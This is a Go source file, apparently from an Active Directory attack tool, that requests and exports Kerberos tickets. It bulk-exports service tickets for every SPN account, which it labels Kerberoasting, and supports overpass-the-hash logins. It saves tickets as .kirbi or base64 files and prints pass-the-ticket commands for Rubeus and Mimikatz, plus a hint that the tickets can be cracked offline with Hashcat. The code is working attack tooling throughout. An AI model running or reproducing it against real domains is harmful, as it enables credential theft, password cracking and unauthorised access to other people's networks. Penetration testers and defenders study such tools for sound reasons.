package kerberos

import (
	"encoding/base64"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"time"

	"github.com/jcmturner/gokrb5/v8/client"
	"github.com/jcmturner/gokrb5/v8/config"
	"github.com/jcmturner/gokrb5/v8/messages"
	"github.com/stingrai-io/stingad/internal/auth"
	"github.com/stingrai-io/stingad/internal/output"
)

// TicketExportFormat represents the export format
type TicketExportFormat string

const (
	FormatKirbi  TicketExportFormat = "kirbi"  // Binary .kirbi format (Mimikatz/Rubeus)
	FormatCCache TicketExportFormat = "ccache" // Linux ccache format
	FormatBase64 TicketExportFormat = "base64" // Base64 encoded ticket
)

// ExportedTicket represents an exported Kerberos ticket
type ExportedTicket struct {
	Type           string // "TGT" or "TGS"
	Username       string
	Realm          string
	SPN            string // Service Principal Name (for TGS)
	EncryptionType string
	Filename       string
	Data           []byte
}

// ExportTGT exports the TGT (Ticket Granting Ticket) for the current user
func ExportTGT(outputDir string, format TicketExportFormat) (*ExportedTicket, error) {
	output.PrintHeader("TGT Export")
	output.PrintInfo("Exporting TGT for current user...")
	output.Print("")

	ctx := auth.GetContext()
	if ctx == nil {
		return nil, fmt.Errorf("authentication context not initialized")
	}

	// For TGT export, we request a ticket for the krbtgt service
	// This gives us the TGT itself
	realm := strings.ToUpper(ctx.Domain)
	krbtgtSPN := fmt.Sprintf("krbtgt/%s", realm)

	output.PrintVerbose("Requesting TGT via krbtgt/%s", realm)

	// Create Kerberos client configuration
	krb5conf := config.New()
	krb5conf.LibDefaults.DefaultRealm = realm
	krb5conf.Realms = []config.Realm{
		{
			Realm: realm,
			KDC:   []string{ctx.DomainController + ":88"},
		},
	}

	// Create Kerberos client (overpass-the-hash when ctx.Hash is set)
	cl, err := NewKrbClient(
		ctx.Username,
		realm,
		ctx.Password,
		ctx.Hash,
		krb5conf,
		client.DisablePAFXFAST(true),
	)
	if err != nil {
		return nil, fmt.Errorf("failed to create kerberos client: %w", err)
	}

	// Login to get TGT
	err = cl.Login()
	if err != nil {
		return nil, fmt.Errorf("failed to login: %w", err)
	}

	// Request a TGS for krbtgt - this gives us access to the TGT
	tgt, _, err := cl.GetServiceTicket(krbtgtSPN)
	if err != nil {
		return nil, fmt.Errorf("failed to get TGT: %w", err)
	}

	// Marshal ticket to ASN.1 DER bytes
	ticketBytes, err := tgt.Marshal()
	if err != nil {
		return nil, fmt.Errorf("failed to marshal TGT: %w", err)
	}

	// Determine encryption type
	encType := GetEncryptionTypeString(tgt.EncPart.EType)

	// Create exported ticket
	exported := &ExportedTicket{
		Type:           "TGT",
		Username:       ctx.Username,
		Realm:          realm,
		EncryptionType: encType,
		Data:           ticketBytes,
	}

	// Generate filename
	timestamp := time.Now().Format("20060102_150405")
	exported.Filename = fmt.Sprintf("TGT_%s@%s_%s.kirbi",
		ctx.Username, realm, timestamp)

	// Export to file
	if err := exportTicketToFile(exported, outputDir, format); err != nil {
		return nil, err
	}

	output.PrintSuccess("TGT exported successfully!")
	output.PrintInfo("User: %s@%s", ctx.Username, realm)
	output.PrintInfo("Encryption: %s", encType)
	output.PrintInfo("File: %s", exported.Filename)
	output.Print("")
	output.PrintWarning("Usage with Rubeus (Windows):")
	output.Print("  Rubeus.exe ptt /ticket:%s", exported.Filename)
	output.Print("")
	output.PrintWarning("Usage with Mimikatz (Windows):")
	output.Print("  kerberos::ptt %s", exported.Filename)

	return exported, nil
}

// ExportTGSForSPN exports a TGS ticket for a specific SPN
func ExportTGSForSPN(spn string, outputDir string, format TicketExportFormat) (*ExportedTicket, error) {
	output.PrintHeader("TGS Export")
	output.PrintInfo("Requesting TGS for: %s", spn)
	output.Print("")

	ctx := auth.GetContext()
	if ctx == nil {
		return nil, fmt.Errorf("authentication context not initialized")
	}

	// Create Kerberos client configuration
	krb5conf := config.New()
	krb5conf.LibDefaults.DefaultRealm = strings.ToUpper(ctx.Domain)
	krb5conf.Realms = []config.Realm{
		{
			Realm: strings.ToUpper(ctx.Domain),
			KDC:   []string{ctx.DomainController + ":88"},
		},
	}

	// Create Kerberos client (overpass-the-hash when ctx.Hash is set)
	cl, err := NewKrbClient(
		ctx.Username,
		strings.ToUpper(ctx.Domain),
		ctx.Password,
		ctx.Hash,
		krb5conf,
		client.DisablePAFXFAST(true),
	)
	if err != nil {
		return nil, fmt.Errorf("failed to create kerberos client: %w", err)
	}

	// Login to get TGT
	err = cl.Login()
	if err != nil {
		return nil, fmt.Errorf("failed to login: %w", err)
	}

	// Request TGS for the SPN
	tgs, _, err := cl.GetServiceTicket(spn)
	if err != nil {
		return nil, fmt.Errorf("failed to get service ticket: %w", err)
	}

	// Marshal ticket to ASN.1 DER bytes
	ticketBytes, err := tgs.Marshal()
	if err != nil {
		return nil, fmt.Errorf("failed to marshal TGS: %w", err)
	}

	// Determine encryption type
	encType := GetEncryptionTypeString(tgs.EncPart.EType)

	// Create exported ticket
	exported := &ExportedTicket{
		Type:           "TGS",
		Username:       ctx.Username,
		Realm:          strings.ToUpper(ctx.Domain),
		SPN:            spn,
		EncryptionType: encType,
		Data:           ticketBytes,
	}

	// Generate filename (sanitize SPN for filename)
	sanitizedSPN := strings.ReplaceAll(spn, "/", "_")
	sanitizedSPN = strings.ReplaceAll(sanitizedSPN, ":", "_")
	timestamp := time.Now().Format("20060102_150405")
	exported.Filename = fmt.Sprintf("TGS_%s_%s.kirbi", sanitizedSPN, timestamp)

	// Export to file
	if err := exportTicketToFile(exported, outputDir, format); err != nil {
		return nil, err
	}

	output.PrintSuccess("TGS exported successfully!")
	output.PrintInfo("SPN: %s", spn)
	output.PrintInfo("User: %s@%s", ctx.Username, strings.ToUpper(ctx.Domain))
	output.PrintInfo("Encryption: %s", encType)
	output.PrintInfo("File: %s", exported.Filename)
	output.Print("")
	output.PrintWarning("Usage with Rubeus (Windows):")
	output.Print("  Rubeus.exe ptt /ticket:%s", exported.Filename)

	return exported, nil
}

// ExportAllSPNTickets exports TGS tickets for all users with SPNs
func ExportAllSPNTickets(outputDir string, format TicketExportFormat) ([]*ExportedTicket, error) {
	output.PrintHeader("Bulk TGS Export (Kerberoasting)")
	output.PrintInfo("Exporting TGS tickets for all users with SPNs...")
	output.Print("")

	ctx := auth.GetContext()
	if ctx == nil {
		return nil, fmt.Errorf("authentication context not initialized")
	}

	// Get users with SPNs
	users, err := ctx.GetUsersWithSPN()
	if err != nil {
		return nil, fmt.Errorf("failed to enumerate users: %w", err)
	}

	if len(users) == 0 {
		output.PrintWarning("No users with SPNs found")
		return nil, nil
	}

	output.PrintSuccess("Found %d user(s) with SPN(s)", len(users))
	output.Print("")

	// Create Kerberos client once
	krb5conf := config.New()
	krb5conf.LibDefaults.DefaultRealm = strings.ToUpper(ctx.Domain)
	krb5conf.Realms = []config.Realm{
		{
			Realm: strings.ToUpper(ctx.Domain),
			KDC:   []string{ctx.DomainController + ":88"},
		},
	}

	cl, err := NewKrbClient(
		ctx.Username,
		strings.ToUpper(ctx.Domain),
		ctx.Password,
		ctx.Hash,
		krb5conf,
		client.DisablePAFXFAST(true),
	)
	if err != nil {
		return nil, fmt.Errorf("failed to create kerberos client: %w", err)
	}

	// Login to get TGT
	if err = cl.Login(); err != nil {
		return nil, fmt.Errorf("failed to login: %w", err)
	}

	var exported []*ExportedTicket

	// Request TGS for each SPN
	for _, user := range users {
		output.PrintInfo("User: %s", user.SamAccountName)

		for _, spn := range user.ServicePrincipalNames {
			output.PrintVerbose("  SPN: %s", spn)

			// Request TGS
			tgs, _, err := cl.GetServiceTicket(spn)
			if err != nil {
				output.PrintError("  Failed to get ticket: %v", err)
				continue
			}

			// Marshal ticket
			ticketBytes, err := tgs.Marshal()
			if err != nil {
				output.PrintError("  Failed to marshal ticket: %v", err)
				continue
			}

			// Create exported ticket
			encType := GetEncryptionTypeString(tgs.EncPart.EType)
			sanitizedSPN := strings.ReplaceAll(spn, "/", "_")
			sanitizedSPN = strings.ReplaceAll(sanitizedSPN, ":", "_")
			timestamp := time.Now().Format("20060102_150405")

			ticket := &ExportedTicket{
				Type:           "TGS",
				Username:       user.SamAccountName,
				Realm:          strings.ToUpper(ctx.Domain),
				SPN:            spn,
				EncryptionType: encType,
				Data:           ticketBytes,
				Filename:       fmt.Sprintf("TGS_%s_%s_%s.kirbi", user.SamAccountName, sanitizedSPN, timestamp),
			}

			// Export to file
			if err := exportTicketToFile(ticket, outputDir, format); err != nil {
				output.PrintError("  Failed to export ticket: %v", err)
				continue
			}

			output.PrintSuccess("  ✓ Exported: %s (%s)", ticket.Filename, encType)
			exported = append(exported, ticket)

			// Small delay to avoid overwhelming the DC
			time.Sleep(100 * time.Millisecond)
		}

		output.Print("")
	}

	// Summary
	output.Print("═══════════════════════════════════════════════════════════")
	output.PrintSuccess("Exported %d ticket(s) to: %s", len(exported), outputDir)
	output.Print("")
	output.PrintWarning("Usage with Rubeus (Windows):")
	output.Print("  Rubeus.exe ptt /ticket:TGS_*.kirbi")
	output.Print("")
	output.PrintInfo("All tickets can also be cracked offline using Hashcat")

	return exported, nil
}

// exportTicketToFile writes a ticket to a file in the specified format
func exportTicketToFile(ticket *ExportedTicket, outputDir string, format TicketExportFormat) error {
	// Create output directory if it doesn't exist
	if outputDir == "" {
		outputDir = "."
	}

	if err := os.MkdirAll(outputDir, 0755); err != nil {
		return fmt.Errorf("failed to create output directory: %w", err)
	}

	var filename string
	var data []byte

	switch format {
	case FormatKirbi:
		// .kirbi is just the raw ASN.1 DER encoded ticket
		filename = ticket.Filename
		data = ticket.Data

	case FormatBase64:
		// Base64 encoded ticket
		filename = strings.TrimSuffix(ticket.Filename, ".kirbi") + ".b64"
		encoded := base64.StdEncoding.EncodeToString(ticket.Data)
		data = []byte(encoded)

	case FormatCCache:
		// TODO: Implement ccache format for Linux
		return fmt.Errorf("ccache format not yet implemented")

	default:
		return fmt.Errorf("unsupported export format: %s", format)
	}

	// Write to file
	filepath := filepath.Join(outputDir, filename)
	if err := os.WriteFile(filepath, data, 0644); err != nil {
		return fmt.Errorf("failed to write ticket file: %w", err)
	}

	ticket.Filename = filepath
	return nil
}

// ConvertTicketToBase64 converts a .kirbi file to base64 format
func ConvertTicketToBase64(kirbiPath string) (string, error) {
	data, err := os.ReadFile(kirbiPath)
	if err != nil {
		return "", fmt.Errorf("failed to read kirbi file: %w", err)
	}

	return base64.StdEncoding.EncodeToString(data), nil
}

// ParseTicketInfo extracts basic information from a ticket file
func ParseTicketInfo(kirbiPath string) error {
	output.PrintHeader("Ticket Information")

	data, err := os.ReadFile(kirbiPath)
	if err != nil {
		return fmt.Errorf("failed to read ticket file: %w", err)
	}

	// Try to unmarshal as Kerberos ticket
	var ticket messages.Ticket
	if err := ticket.Unmarshal(data); err != nil {
		return fmt.Errorf("failed to parse ticket: %w", err)
	}

	// Extract information
	output.PrintInfo("Realm: %s", ticket.Realm)
	output.PrintInfo("Server Name: %s", ticket.SName.PrincipalNameString())
	output.PrintInfo("Encryption Type: %s", GetEncryptionTypeString(ticket.EncPart.EType))
	output.Print("")

	return nil
}
